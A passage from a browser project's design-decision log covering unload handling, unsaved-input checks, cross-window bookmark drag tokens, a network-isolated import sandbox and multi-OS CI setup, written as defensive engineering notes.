from the page). Every dialog of a window, whatever asked (a navigation, a tab close, the
window closing, the app quitting), goes through one queue, so one is shown at a time, and
its tab is activated right before it shows. While it is up the page may not go
fullscreen or open popups (its `beforeunload` just gave it transient activation). Leave
sets a one-shot bypass, valid for 10 s, and repeats the recorded action (load the same
target, reload, history step, close). The action is recorded when main starts it and is
valid for 10 s.
A navigation the page starts itself (a link, `location.href`) stays cancelled: main does
not know its target, as before D11.

- Closing a tab (Cmd+W, the close button, close-others, closing a group) on a page the
  user acted on runs `close({ waitForBeforeUnload: true })`; if the page answers nothing
  within 5 s, the tab is closed anyway. Untouched pages close at once, without running
  `beforeunload` (as before). A tab waiting for its page to close is never picked as the
  next active tab (closing a group or several tabs keeps showing a tab that stays).
- Closing a window: its `close` event is prevented while any tab the user acted on is
  live, not being closed already (its own close asks it) and not yet agreed to leave;
  those tabs are unloaded one at a time (5 s each), an objection asks the user, Stay
  cancels the close (agreements are forgotten; the shown tab loads again if its page had
  already gone) and Leave goes on. A page the user acts on after agreeing is asked again.
  Private windows behave the same.
- Quitting (`installLeaveOnQuit`, registered before the session save): `before-quit` is
  prevented while any window needs asking, and the session is saved then (not frozen: a
  held quit may still end in SIGTERM, a logout or a crash). Windows are asked one at a
  time until none needs asking, a window the user acted on meanwhile included; then the
  app quits again from a later task (`setImmediate`: a quit made while `before-quit` is
  still being dispatched, microtasks included, is ignored; see `lifecycle.ts`). While that
  quit runs, windows close without asking. Stay anywhere cancels the quit (windows asked
  before get their shown tab back); nothing was frozen, so the session keeps saving. Only
  the user's answer is waited for; no page can hold the quit for more than 5 s.
- The OS ending the session never asks: `powerMonitor` 'shutdown' (Linux, macOS: shutdown,
  restart, logout) and a window's 'session-end' (Windows) save the session and quit
  without dialogs. Without `preventDefault()` on 'shutdown' (Electron 45's typings give
  the listener no event), the OS does not wait for the quit; the session is already
  saved. Linux SIGTERM goes through `before-quit`: with pages to ask it is held (the
  session saved first), so a session manager's later SIGKILL loses nothing saved.

Observed with Electron 45.5 on macOS arm64 (standalone scripts and the e2e tests):

- A preventing handler produces `will-prevent-unload` 1–2 ms after `close()`; without
  `preventDefault()` the webContents stays alive and scriptable, a second attempt asks
  again, and no dialog appears (e2e: `dialog.showMessageBox*` stubbed and counted).
  `close({ waitForBeforeUnload: true })` fires it even for a page without user
  activation, **and running the handler gives the page user activation**
  (`hasBeenActive`/`isActive` false before, true after a refused close; an independent
  review found this). Before the gesture rule, one refused discard of a page nobody had
  touched left it sticky-activated, so typed addresses, Reload and Back then failed
  silently, and it had ~5 s of transient activation in the background (fullscreen,
  clipboard and file choosers need it). Now a page without the user's input is never
  left refusing; a discard refused by a page the user did act on still grants it
  activation it effectively already had. Closing or quitting runs the handler of a hidden
  page the user acted on the same way, before its dialog activates it; so fullscreen is
  denied to any tab its window does not show or that a dialog is up for
  (`permission-handlers.ts`), and popups to a tab a dialog is up for. Running the handler
  only after activating each tab was rejected: closing a window would flip through its
  tabs.
- Browser-initiated navigations (`loadURL`, reload, history) away from a page without
  user activation do not run its `beforeunload` at all (Chromium's own gesture rule).
- A page without a handler, or whose handler throws, is destroyed within ~2 ms.
- A handler that hangs (busy loops of 1.5 s, 4 s and 60 s): Chromium gives up after
  1,002–1,005 ms and destroys the page, whether or not its view is attached to a window.
  It does not while a debugger is attached (Playwright): then the handler's own answer
  counts when it ends, which is what the e2e tests exercise through the 5 s timeout.
- After `will-prevent-unload` is cancelled, Chromium finishes the attempt only when the
  page's answer arrives; an unload started before that is dropped. Before repeating an
  action after Leave, main waits for one isolated-world round trip (`settleUnload`, at
  most 1 s).

**Rejected:** ignoring every objection (`preventDefault()` always, D7's behaviour: pages
lose work); keeping every objecting page (the activation leak above, and any page could
pin itself in memory); dispatching a synthetic `beforeunload` from a script (runs page
code outside the real unload, and its result is not reliable); asking the user before a
discard (a background tab discarded under memory pressure should not interrupt; keeping
the tab is the safe answer); `showMessageBoxSync` or a page-supplied message (blocks main;
page text in browser UI); holding a refusing tab until the next document only (a user who
saved and came back would keep it forever).

### D-082 — A read-only isolated-world check for unsaved form input (2026-12-01)

**Decision:** Before unloading (D-081), main asks the page whether a form control holds
input the user has not submitted, which also covers changes made with the mouse only (a
checkbox, a select, a slider, a date or colour picker, a file chosen or dropped on a file input) that
D-066's typing detection cannot see. `Tab.checkUnsavedInput` runs one fixed script
(`src/main/tabs/unsaved-input.ts`) with `executeJavaScriptInIsolatedWorld(1081, …)`, no
user gesture: it walks the main document, open shadow roots and same-origin frames
(`contentDocument`) and compares `checked`/`defaultChecked`, each option's `selected`
with what a form reset would select (the last `selected` option, or the first enabled one
of a one-row select), `value`/`defaultValue` (an `<input>`'s default as its type
sanitizes it: a detached `<input>` gets the same `min`, `max`, `step`, `multiple`,
`value` and, last, `type`, since Chromium sanitizes when the type is set), and chosen
files. More than 200,000 elements count as unsaved. It returns a boolean; only
`true`/`false` are accepted. A page with unsaved input is held like a refusing one; a
page that does not answer within 2 s (busy or hung), fails, or answers anything else is
held for 10 minutes and then asked again. The check runs only for the tab about to be
discarded, so at most 3 pages per memory check; on a small page 20 checks took 2 ms.
Typing still keeps a tab (D-066): it also covers rich-text and canvas editors no form
check sees. Internal `dainamo://` pages are not checked (they save as they go and have
no `beforeunload` of their own). The same world answers one more fixed boolean read,
`navigator.userActivation.hasBeenActive`, for D-081's gesture rule, and a no-op round trip
(`settleUnload`) after a cancelled unload.

Limits: a field a script filled in counts as unsaved, since only its `defaultValue` (the
HTML `value` attribute) is compared. Frameworks that set `value` as a property (Vue's
`v-model`, Angular, Svelte, React for uncontrolled inputs without `defaultValue`) make a
page with prefilled data look unsaved, so such pages stay in memory; that errs on the
safe side. The first check creates the isolated world's context in each frame it runs in
(its own built-ins and wrappers, kept until the page goes; not measured); only pages about to be discarded pay it.

This replaces D-066's "main does not run code in web content" for this one purpose
(docs/security.md, "Tab discarding: asking the page"). The isolated world has its own
built-ins, prototypes and DOM wrappers, so page script cannot change what the check
calls (observed: a page that replaced `HTMLInputElement.prototype.checked` with a
throwing getter in its own world did not affect it); it shares only the DOM. A page that
fakes a clean DOM only loses its own state; one that fakes unsaved input only stays in
memory, as a `beforeunload` handler already allows. The script runs under the page's
strictest CSP (e2e: `default-src 'none'`).

**Rejected:** (a) counting mouse input that changes form controls: `input-event` gives
only coordinates, so main would need to hit-test the page anyway, and counting every
click keeps nearly every tab; running the check in the page's main world (page script
could tamper with it and observe it) or through a preload (web content gets none, an
invariant); reading cross-origin frames: `WebFrameMain.executeJavaScript` runs only in a
frame's main world, so such frames (e.g. an embedded payment or comment form) are not
read, and typing in them may not reach `input-event` either (it does not in the PDF
viewer's out-of-process frame); `contenteditable` and canvas editors (no defaults to
compare with; typing covers them); state a page keeps only in script (a drag-and-drop
board): nothing to read, only its own `beforeunload` can protect it.

### D-083 — No "capturing now" signal: the capture grant still keeps a tab (2026-12-01)

**Decision:** A tab granted the camera, microphone or screen capture is still kept from
discarding until its next document (D-066). Electron 45 has no signal for a page that is
capturing right now. Checked: `webContents.isBeingCaptured()` (whether the page is being
captured by the app, not capturing), `isCurrentlyAudible()` and `audio-state-changed`
(output only), `media-started-playing`/`media-paused` (playback; a call's remote video
plays, a muted local preview may not), the session's permission request and check
handlers (requests, not stream state), `desktopCapturer` (sources to pick), and
`WebFrameMain` (no media state). An isolated world cannot see the page's `MediaStream`
objects, which live in the page's own world. Chromium's per-tab capture indicator is not
exposed.

**Rejected:** guessing from audibility or playback (a call on mute would be discarded);
re-asking the permission (prompts the user); a main-world script tracking streams (page
code could hide them, and main runs nothing in the page's world).

### D-084 — Bookmark drags between windows: a main-side registry of drag tokens (2026-12-01)

**Decision:** A bookmark or folder dragged from the bookmarks bar or from a
`dainamo://bookmarks` row carries the fixed type `application/x-dainamo-bookmark-drag`
whose **data** is a random token (never in a type name), besides D-075's per-drag nonce type
`application/x-dainamo-drag-<nonce>` (independent of the token), which still tells a
renderer its own drag. The renderer that starts the drag registers the token with main
(`bookmarks:drag-start {id, token}`) and reports the drag's end
(`bookmarks:drag-end {token, settled}`), also when its record goes stale or a new drag
replaces it. A bar or bookmarks page in any window accepts a drag with the fixed type during
`dragover` (types only), and on `drop`, if it has no drag of its own in progress, reads the
token from the data and drops `{kind: 'registered', token}` through the usual
`bookmarks:drop`; main takes the token and moves the bookmark it stands for, with D-075's
slot rule and surface rules (the browser UI targets the bar and its folders; the page moves
bookmarks only). A drop inside the renderer that started the drag still sends the bookmark
id, as before. A drop main refuses is said briefly on the bar ("That could not be moved
there."), as the bookmarks page already does.

The registry (`src/main/bookmarks/bookmark-drags.ts`): a token is used once (taking it
forgets it, whatever the move's outcome); it expires 60 s after the drag started; at once
when the source reports the drag **settled** (`settled: true`: dropped in the source's own
renderer, replaced by its next drag, or a `dragend` with `dropEffect` `none`, a cancel);
otherwise 2 s after the source's `dragend`, not at once, because a drop in another window
and the source's `dragend` arrive from two different renderers and either can reach main
first; each sender has at most one drag (a new one replaces it); only the sender that
registered a drag can end it; a live token is never reassigned; a sender's webContents
being destroyed, or its main frame starting to load another document
(`did-start-navigation`), drops its drag. Main checks the id is an existing non-root node,
and for the browser UI a direct child of the bar root (the bar drags only its own items).
Only the browser UI and `dainamo://bookmarks` can register, end or drop tokens.

- **The token is made by the renderer** (`crypto.randomUUID()`, validated by zod as a
  lowercase v4 UUID), not by main as first planned: `dragstart` must set the drag's types
  synchronously, and an IPC answer is asynchronous. The registering surfaces are trusted
  and can already move any bookmark by id, so a renderer-chosen token gives them nothing
  new; main still refuses a token that another live drag holds.
- **Pages:** a web page can forge the type but not a live token (122 random bits). A page
  that the drag passes over sees only the types: Chromium keeps drag data protected during
  `dragenter`/`dragover` (`getData()` returns ''), and the data reaches only the document
  the drag is dropped on. A first version put the token in the type name, which every page
  under the drag can read; review moved it into the data. A drop on a web page itself does
  hand that page the token, but the source then gets `dragend` with a drop effect (not
  settled), so the token lives 2 s more: the page would still need a second drag of its own
  that the user drops on the bar within those 2 s, and could only move that bookmark
  (docs/security.md).
- **Private windows:** dragging moves profile bookmarks, which D-051 already lets private
  windows change (they add bookmarks, and reorder the bar by drag since D9). Nothing about
  the private session is written.
- The receiving window does not know the dragged id, so its marker may show a gap next to
  the item itself (main makes that a no-op) and a folder dropped into itself is refused by
  main (`cycle`), not by the hit test.

**Rejected:** main issuing tokens ahead of time for the renderer to bind at `dragstart`
(more state and a race on the first drag, for no gain with trusted senders); reading the
bookmark id from `DataTransfer` data (forgeable); clearing a token at `dragend` at once
(loses real cross-window drops to the race); a token per window instead of per drag; the
token in the type name (readable by every page the drag passes over).

### D-085 — "Move to…" uses the lazy folder tree (2026-12-01)

**Decision:** The bookmarks page's "Move to…" dialog shows the same lazy, virtualized ARIA
tree as the page (D-076, D-077) in a 288 px box instead of a `<select>` of every folder. The
branch state and loading (`use-folder-branches.ts`: open/close, "Show more" with the
restart rule) is shared by the page and the dialog. On opening, the dialog loads the roots
and the way down to the node's current folder (that folder is chosen and focused); other
branches load when expanded. The folder being moved is shown but disabled
(`aria-disabled`) and cannot be opened, so nothing below it can be chosen; main still
refuses cycles. Arrow keys move, Enter or a click chooses, the chosen folder is named under
the tree, and Move is off while the choice is the current folder.

Measured on macOS arm64 (built app, Playwright, the 100,000-node profile of D-076): opening
the dialog 119–124 ms (four runs).

**Rejected:** a lazy `<select>` (options cannot load on demand or show depth accessibly); a
search field instead of the tree (useful later, but not a replacement for browsing).

### D-086 — The bar shows a tab's drop marker only when its window is in front (2026-12-01)

**Decision:** During a detached tab drag (D-065), main's pointer poll also works out whether
the source window is the topmost window under the pointer (`windowUnder`, as D-075's release
check) and sends the source's browser UI `tabs:drag-over-own-window-changed {over}` when
that changes (first answer at detach). The browser UI keeps the bar's candidate target and
that flag separately and shows the marker only when both say so; the flag resets when the
drag ends. The release is still confirmed with `tabs:drag-over-own-window`.

**Rejected:** asking main on every pointer move (a round trip per event for a value main
already computes 60 times a second); hiding the marker only on release (the user would see
a target that does not take the drop).

### D-087 — Import parsing moves into an OS-sandboxed hidden renderer (2026-11-30)

**Context:** D-071 put import parsing in an Electron utility process and recorded that it
is not an OS sandbox: Node's `--permission` is not honoured there, so a parser bug could
read any file the user can. D13 asks for parsing in a process with no file system and no
network. Checked first (Electron 45.5.0): `utilityProcess.fork`'s options are `env`,
`execArgv`, `cwd`, `session`, `partition`, `stdio`, `serviceName`,
`allowLoadingUnsignedLibraries`, `disclaim` and `respondToAuthRequestsFromMainProcess`;
there is no sandbox option, and a Node-enabled utility process keeps the user's file
access.

**Decision** (`src/main/import/sandbox-view.ts`, `src/main/import/sandbox/`,
`src/preload/import-sandbox.ts`; supersedes D-071's process, keeps its protocol rules,
copies, limits and self-check gate):

- **One hidden `WebContentsView` per import**, never in a window, with
  `secureWebPreferences()` (`sandbox: true`, `contextIsolation`, no `nodeIntegration`,
  `webSecurity`) on its own in-memory partition, registered with the contents role
  `import-sandbox` (no IPC surface, no navigation; window.open is denied for all
  contents). It loads `dainamo://import-sandbox/`, which main serves on that partition
  only: a fixed HTML page with a strict CSP (D-089) and one module script, the sandbox
  bundle read from `app.asar`. It is closed when the import ends, is cancelled, fails, its
  port closes, its renderer goes away or stops responding (`unresponsive`), or the app
  quits. A sandbox that has not loaded its page and taken its port within 30 s is closed
  and the import fails (the 120 s silence timeout starts only once it runs). Closing it
  while it starts logs no error (an aborted load after exit is expected). The host keeps
  the view itself referenced: a view in no window that nothing references is
  garbage-collected with its webContents (found by the 150,000-visit e2e test, which
  stopped after the first batch). The partition is set up once per run; a setup that
  failed is tried again by the next import.
- **Transport:** on `did-finish-load` main posts one `MessageChannelMain` port to the
  preload, which only forwards it to the page with `window.postMessage` to its own
  origin. The page keeps the first port and ignores everything else; the preload exposes
  nothing.
- **Main does all file access; the sandbox never gets a path.** The job carries source
  indices. The sandbox sends `read {source, again}`; main opens the file (or copies the
  database with its side files, D-071), sends `source` (its parts and sizes), then chunks
  of at most 8 MB, each only after the previous `chunk-received`, then `source-end` once
  the files did not change size, or `source-failed` with the reason the page shows. A
  file may be read once and a database twice (`again`: the first copy was torn).
  Results, pacing (`next`), cancelling, duplicates and the 120 s silence timeout are
  D-070/D-071's, and every message from the sandbox is still zod-checked. **Turn order
  is enforced by main**, not left to the sandbox: after a result is delivered, anything
  before main's `next` (another result, a `read`) is a violation, as is anything after
  `done`, so at most one result is ever queued in main however fast a compromised
  sandbox sends (each `history` message can hold 500 visits); `chunk-received` is
  accepted only for a chunk sent, and `read` only between results. A violation closes the
  sandbox and fails the part (unit-tested; removing the "before next" check fails 2
  tests).
- **Build:** the sandbox entry is still built with main's bundle through `?modulePath`
  (now `out/main/chunks/import-sandbox-<hash>.js`, an ES module with no imports).
  `scripts/verify-build.ts` parses it and fails on any import, export (but the empty
  `export {}`), `import()`, `require()` call or use of `Buffer`, `__dirname` or
  `__filename`; ESLint forbids Electron, Node built-ins and main's logging, app and IPC
  modules under `src/main/import/sandbox/`. The packaged archive must hold that bundle
  and `out/preload/import-sandbox.cjs`.

**Rejected:** keeping the utility process (no OS sandbox, above); a sandboxed
`utilityProcess` without Node (Electron 45 offers none); a `Worker` inside the browser
UI's renderer (shares the chrome's process and its preload API); parsing SQLite in main
(main would open untrusted databases). This reverses D-071's rejection of a hidden
sandboxed renderer: SQLite now runs as WebAssembly (D-088).

### D-088 — SQLite's official WebAssembly build parses databases in the sandbox (2026-11-30)

**Context:** a sandboxed renderer has no `node:sqlite`, and main must not open untrusted
databases (D-087), yet Firefox, Chrome and Safari history are SQLite files, often with a
write-ahead log or hot journal from a running browser.

**Decision:**

- **Dependency:** `@sqlite.org/sqlite-wasm` 3.54.1-build1, the SQLite project's own
  WebAssembly build (wrapper Apache-2.0, SQLite public domain), pinned exactly. It is a
  devDependency because it is bundled into the sandbox script, so the packaged app ships
  no `node_modules` for it (D-036). Reason: it is the only way to read SQLite in a
  renderer without writing a SQLite parser ourselves.
- **Bundling:** `scripts/vite/sqlite-wasm.ts` points the package name at its browser
  build (main's build would otherwise pick its Node build) and inlines `sqlite3.wasm` as a
  base64 `data:` URL (Vite inlines only for browser builds), passed to the module as
  `wasmBinary`: the sandbox fetches nothing at run time. The vitest config uses the same
  build, so unit tests run the sandbox's SQLite. The page CSP allows `'wasm-unsafe-eval'`
  for this page only.
- **Opening:** each part arrives in one WebAssembly heap buffer and becomes a file in
  Emscripten's in-memory file system (`sqlite3_js_posix_create_file`), a missing side
  file an empty one; then `new oo1.DB(name, 'w')`, `PRAGMA locking_mode=EXCLUSIVE` (WAL
  without shared memory), `trusted_schema=OFF`, `cell_size_check=ON`, a schema read (this
  replays the WAL or rolls back a hot journal, in memory only) and `query_only=ON`.
  Unit-tested: WAL-only rows are read, a torn write with its journal is rolled back,
  writes and `ATTACH` fail, non-databases fail with our error, and 300 seeded damaged
  databases end in SQLite or schema errors, never a crash or hang. A copy that does not
  open is asked for once more (D-071's torn-copy retry, now driven by the sandbox).
- **Memory, measured:** the heap stops growing after three 512 MB buffers (about 2 GB,
  Node, same build), and a database costs about twice its size while it is written into
  the in-memory file. `MAX_IMPORT_DATABASE_BYTES` drops from 1 GB to **512 MB** (with
  side files); parts of 2 GB or more are refused before allocating, and an allocation that
  fails is reported as `no-memory` (a new failure reason), which Settings words as "not
  enough memory to read it" without quoting a limit. The "too large" message quotes the
  limit of the file the part comes from: the database limit for history and Firefox's
  bookmarks (`places.sqlite`), the file limit for Chrome's and Safari's bookmarks and
  bookmark files.
- **License notice:** the package's wrapper is Apache-2.0 (it ships no LICENSE file;
  `resources/licenses/Apache-2.0.txt` holds the standard text), and its bundle contains
  SQLite (public domain) and Emscripten glue (MIT and NCSA). Dainamo had no third-party
  notices at all, so `THIRD_PARTY_NOTICES.md` now lists every package bundled into the app
  (`@sqlite.org/sqlite-wasm`, `lucide-react`, `react`, `react-dom`, `scheduler`,
  `tailwindcss` for its compiled CSS, `zod`, `zustand`) with version, license, source and
  license text. It is generated (`npm run notices`) from lists each build writes
  (`out/*/.bundled-packages.json`, from the module graph, left out of the package);
  `scripts/verify-build.ts` fails when the file does not match the build, and
  `scripts/verify-package.ts` when the packaged app lacks it next to `app.asar` or it
  differs from the repository's. Electron's and Chromium's licenses ship with Electron.

**Rejected:** sql.js (an older third-party build of SQLite); opening databases in main
and sending rows (main would parse untrusted databases); writing our own read-only
SQLite page parser (WAL and journal handling, a large hostile-input surface).

### D-089 — The import sandbox's network isolation is layered and checked at run time (2026-11-30)

**Context:** the sandbox parses hostile bytes in a renderer. A renderer can make requests,
so "no network" has to be enforced around it, not assumed.

**Decision:**

- **Three layers:** the page CSP (`default-src 'none'`, `script-src 'self'
'wasm-unsafe-eval'`, and `'none'` for `base-uri`, `form-action`, `frame-ancestors` and
  `object-src`, plus Trusted Types with no policy); the partition's
  `webRequest.onBeforeRequest`, which cancels every URL but the page and its script (the
  first blocked request of each sandbox is logged at info level with its scheme, and the
  count when the sandbox closes); and the partition's proxy, a dead port on `127.0.0.1`
  with loopback not bypassed, with WebRTC limited to proxied routes. Permissions,
  downloads and spellcheck are off on that partition. New windows are denied and
  navigations of the sandbox are refused by main (logged at info level: a hostile file
  may steer the page, and the self-check tries it).
- **Run-time check** (`checkSandboxIsolation`, behind D-071's switch and environment
  variable, run by the e2e tests and the packaged smoke test): from inside the sandbox's
  page it tries fetch, XHR, WebSocket, an image, a module import, a `file://` read,
  `window.open` and `location.href =` (the last two are not covered by the CSP) against
  a local HTTP server, sends a beacon, lists Node and bridge globals, and from main makes
  a request through the partition. It passes only if every attempt fails (the page stays
  where it is, `window.open` returns null), the server sees **no connection**, the
  session request fails with `ERR_BLOCKED_BY_CLIENT` (the request blocking, not the
  proxy), and no Node or bridge name exists. `sendBeacon` only says whether it queued the
  beacon (observed: `queued`), so the beacon is judged by the connection count alone. The
  CSP stops most in-page attempts before they reach the request blocking: that the
  request blocking and the proxy hold on their own is shown by the session request and
  by the mutation runs below, not by the in-page outcomes.
- **Mutation-checked:** with the request blocking disabled, the check fails
  (`ERR_PROXY_CONNECTION_FAILED` instead of `ERR_BLOCKED_BY_CLIENT`); with the blocking
  disabled, the CSP opened to `connect-src *; img-src *` and the proxy removed, the
  server sees 4 connections and the in-page fetch succeeds; with the CSP opened and the
  proxy removed but the blocking kept, the check passes. In-page outcomes alone are a
  lower bound (an XHR without CORS headers fails even when it reached the server), which
  is why the connection count decides.

**Not covered:** DNS prefetch and preconnect hints (untested), a renderer exploit that
also escapes Chromium's sandbox, and Windows and Linux (untested).

---

### D-090 — Continuous integration on GitHub Actions: macOS, Windows and Linux (2026-12-01)

**Context:** until D14 every test, build and installer had only run on one macOS arm64
machine. Windows and Linux were configured but never exercised.

**Decision:**

- **One workflow, `.github/workflows/ci.yml`,** on pushes to `main` and to milestone
  branches (`d1*`, pushed for CI before they have a pull request), on pull requests and
  on `workflow_dispatch`, so a branch with a pull request does not run twice; two jobs per
  OS: `check and e2e` (`npm ci`, `npm run check`, `npm run test:e2e`) and
  `package and smoke test` (`npm run dist:dir`, `npm run test:packaged`, `npm run dist`,
  then the installed app, D-092). OS matrix: `macos-15` (arm64), `windows-2025` (x64),
  `ubuntu-24.04` (x64); Linux e2e and smoke runs go through `xvfb-run` with a 1920×1080×24
  screen. `fail-fast: false`, so one OS failing never hides another's result.
- **Hygiene:** `permissions: contents: read` for the whole workflow; no
  `pull_request_target`; no secrets; `persist-credentials: false` on checkout; every
  third-party action pinned to a full commit SHA with its version in a comment;
  `concurrency` per ref with superseded runs cancelled (except on `main`, where every run
  finishes); `timeout-minutes` 60 (tests) and 45 (packaging). Nothing is signed
  (`DAINAMO_SIGN` is never set) or published.
- **Node** comes from `.nvmrc` (24, the LTS line; `engines` still allows 22.18+), with
  npm's cache. Node 24 ships npm 11, and a step fails the job if it does not, rather than
  upgrading npm in place. A one-off CI run on Node 22.18.0, the `engines` floor, failed
  15 of 2,254 unit tests (`node:sqlite` "column index out of range" in the history and
  shortcut repositories, and a `windows-1252` bookmark file not decoded), so that floor
  does not hold; raising `engines` is left to a separate decision.
- **Line endings:** `.gitattributes` (`* text=auto eol=lf`, images binary). Without it,
  Windows checkouts get CRLF files and the Prettier check fails on every file.
- **Every e2e run** uploads `test-results/` (Playwright traces and the app's `main.log` of
  each failed attempt) and `playwright-report/` (an HTML report; the CI reporter is now
  `list` + `github` annotations + `html`) as an artifact kept 7 days, also when the job is
  green, so a test that passed on its retry keeps the evidence of its failed attempt
  (`trace: 'retain-on-first-failure'` on CI). CI-only settings check `CI === 'true'`.
- **One e2e retry on CI only** (`retries: 1` when `CI` is set; local runs never retry),
  added after every failure with a findable cause was fixed (D-093) and single,
  different tests still failed on shared runners. A test that passes on its retry is
  reported as "flaky" in the log and the annotations, and each one is listed as a known
  flake (docs/phase-1-plan.md, D14; MISSING_FEATURES.md).

**Rejected:** one job per OS running everything in sequence (slower feedback, and a
packaging failure would hide e2e results); a Node version range from `engines` (setup-node
would pick whatever is newest); retries outside CI, or more than one.

---

### D-091 — Linux CI runners: Chromium's sandbox through AppArmor profiles, as on a user's machine (2026-12-01)

**Context:** Ubuntu 24.04 restricts unprivileged user namespaces through AppArmor
(`kernel.apparmor_restrict_unprivileged_userns=1`), which Chromium's namespace sandbox
needs. Electron in `node_modules` and the unpacked app in `dist/` have no profile, so
without host setup Chromium aborts ("No usable sandbox!"). The app must never run with
`--no-sandbox` or `ELECTRON_DISABLE_SANDBOX`, and fuses stay as they are.

**Decision:** `.github/scripts/linux-sandbox-host.sh` prepares the runner, before any
Electron binary starts:

1. it **sets** the restriction to 1 (whatever the runner image chose) and checks that an
   unconfined `unshare -Ur true` now fails, so CI runs under the same rule as a default
   Ubuntu 23.10+ desktop;
2. it installs one AppArmor profile per binary (`node_modules/electron/dist/electron` in
   the test job, `dist/linux-unpacked/dainamo-browser` in the packaging job) that allows
   `userns`, the same kind of profile the deb installs for `/opt/Dainamo Browser/`
   (`flags=(unconfined)`, `userns,`).

Chromium then uses its namespace sandbox, the mechanism the installed deb uses on Ubuntu.

**Playwright turned the sandbox off.** Playwright's `_electron.launch` prepends
`--no-sandbox` on Linux unless `chromiumSandbox: true` is passed. The first CI runs showed
it in the Electron command line (`electron -r …/loader.js --no-sandbox --inspect=0 …`):
the zygotes ran with `--no-sandbox`, and renderers kept seccomp-bpf but shared the
browser's PID namespace. `launchApp()` now passes `chromiumSandbox: true`, and
`security.spec.ts` asserts that the app's command line has neither `--no-sandbox` nor
`--no-zygote-sandbox` (on every platform).

The sandbox is checked, not assumed: on Linux `ProcessMetric.sandboxed` is not reported,
so `security.spec.ts` and the packaged smoke test read each renderer's `/proc/<pid>/status`
and require `Seccomp: 2` (seccomp-bpf) and a PID namespace of its own (`NSpid` with more
than one id); the PID namespace check is what caught Playwright's switch. macOS and
Windows keep asserting `sandboxed`.

**Rejected:** `sysctl kernel.apparmor_restrict_unprivileged_userns=0` (relaxes the whole
host, and would test a configuration users of Ubuntu do not have); a root-owned SUID
`chrome-sandbox` (works, but exercises the setuid sandbox, which the deb only falls back to
where AppArmor cannot help, and adds a root-owned binary to the workspace); `--no-sandbox`
and `ELECTRON_DISABLE_SANDBOX` (never).

---

### D-092 — The packaged smoke test runs on Windows and Linux and against installed apps (2026-12-01)

**Decision:**

- `scripts/smoke-packaged.ts` takes `--executable <path>` to test another copy of the app
  than the host's unpacked one in `dist/`. CI uses it for the app the deb installed
  (`/opt/Dainamo Browser/dainamo-browser`, after `sudo apt-get install ./dist/*.deb`,
  which exercises the deb's post-install AppArmor profile: the job also fails if
  `chrome-sandbox` came out SUID, which would mean the profile was not used), the app the
  NSIS installer installed silently (`/S`, per user, under
  `%LOCALAPPDATA%\Programs\dainamo-browser`), and the app inside the mounted dmg (after
  `codesign --verify --deep --strict`).
- **Quitting on Windows:** Windows has no SIGTERM (Node's `kill()` terminates the process
  at once, exit code 1), so the test runs `taskkill /PID <pid>` without `/F`, which posts
  `WM_CLOSE` to the app's windows; the app quits as when the user closes its last window,
  with exit code 0 and its shutdown logged. The test no longer refuses to run on Windows.
- **Linux sandbox check:** the plain launch finds the app's renderers through `/proc` (the
  process tree under the app's pid; Chromium rewrites zygote children's command lines into
  one space-separated string) and requires seccomp-bpf and their own PID namespace, as
  D-091's e2e check does.

**Rejected:** a quit hook in the app for the test (D-035: nothing in the app exists for
the smoke test); `taskkill /F` (not a graceful quit).

---

### D-093 — What CI found on Windows and Linux, and how tests deal with CI hosts (2026-12-01)

**Context:** the first runs on Windows and Linux failed in unit and e2e tests that had
only ever run on macOS. Each failure below was traced to its cause and fixed there, not by
a retry. Two later stalls without a found cause are under "Still open", with what was
relaxed for them.

**Decision — product code:**

- `chromeUserDataDir` and `browserLocations` (D-057, D-072) build paths with the target
  platform's rules (`path.win32` for Windows, `path.posix` otherwise), not the host's: they
  take the platform as an argument, and on Windows `join` turned macOS and Linux paths into
  backslashed ones.
- `.gitattributes` keeps LF line endings in Windows checkouts (D-090).
- **Ad blocking (refines D-095):** "anything in a tab showing a `dainamo:` page" is never
  blocked only when the request's initiator is opaque. A request with a web initiator comes
  from a web document: the next page's subresources can reach main before it hears of the
  commit (D-099 counts them for that reason), and until then the tab still reports the
  page before. On a Linux runner the first page opened from the new-tab page got its
  tracker script through (the shield counted 1 of 2). Requests from internal pages carry
  a `dainamo:` initiator and are still never blocked. Left over: in the same short window,
  a request with an opaque initiator (a sandboxed or `data:` frame of the next web page)
  is still taken for the internal page's and let through; telling them apart needs the
  request's frame and its document, which the blocker does not read yet.

**Decision — tests that assumed macOS:**

- Ctrl+F is a reserved shortcut on Windows and Linux (D-037), so "keys that are not
  browser shortcuts reach the page" sends it on macOS only.
- Closing the last window quits the app off macOS, so `leave-site.spec.ts` closes a window
  while a second one keeps the app running, then reads the dialogs; before, it raced the
  quit.
- Path expectations in unit tests use the host's `join` where the code uses real host
  paths (`parseProfilesIni`).

**Decision — tests that assumed a fast, large, focused desktop:**

- Waits on state instead of fixed times or one-shot reads: the session rows of both
  windows, a background tab's URL, the download manager's completed event (a 20 ms sleep
  was not enough on Windows), the OS focus moving to a new window before a menu command
  without a window.
- Two downloads of the same file wait for the first to land before the second starts: a
  second navigation sent before the first turned into a download replaced it (Windows).
- The context menu's "bounded prefix of a huge selection" test timed itself against a fixed
  50 ms, which a macOS runner missed (54 ms). It now compares the huge selection with the
  same text cut to the scanned length (at most 5× + 10 ms); scanning everything again
  fails it (424 ms against a 10 ms bound, mutation-checked).
- Sizes from the window: the AI sidebar's widest is "560 px or half the window", and the
  macOS runner's display is 1024 px wide (seen as a 512 px maximum).
- The drag of a group onto another window first moves the dragged-from window off the
  target strip: on a small display the new window opened over it, and the pointer finds
  the topmost window.
- `killApp()` replaces `process.kill('SIGKILL')` plus a 500 ms sleep: on Windows the killed
  browser's child processes kept running with its stdio handles (Playwright never saw the
  app close) and the relaunch on the same profile exited at once with code 0. On Windows
  it now kills the whole tree (`taskkill /T /F`), and on every platform waits until each
  process of the app has exited. Whether a real crash on Windows leaves the profile busy
  for a relaunch was not investigated beyond this.
- Two SQLite test setups committed row by row: 200 inserts with a rollback journal (each
  commit flushes the journal and the file) and 10,000 favicon links. On a Windows runner
  the first took over 5 s and the second most of the default 5 s timeout. The inserts now
  run in one transaction; the favicon test's timeout is 30 s, and the deletion it measures
  is still held to 1.5 s.
- The import pacing tests (D-070) started their clock before writing the fixture profile
  to disk and opening the database, so the first "slice of main's work" was the test's own
  setup: on Windows runners it was the longest slice in every run (90–140 ms alone,
  407–619 ms in the full suite, measured with a temporary per-slice log). The clock now
  starts when the import starts (see "Still open" for its bounds on CI).
- "A crash still restores the last save" waited for three saved tabs, but a save of three
  tabs can still hold the last opened tab as active (macOS runner); it now waits for the
  saved active tab.
- The wallpaper store's "same size and timestamps" test waits 50 ms on Windows before
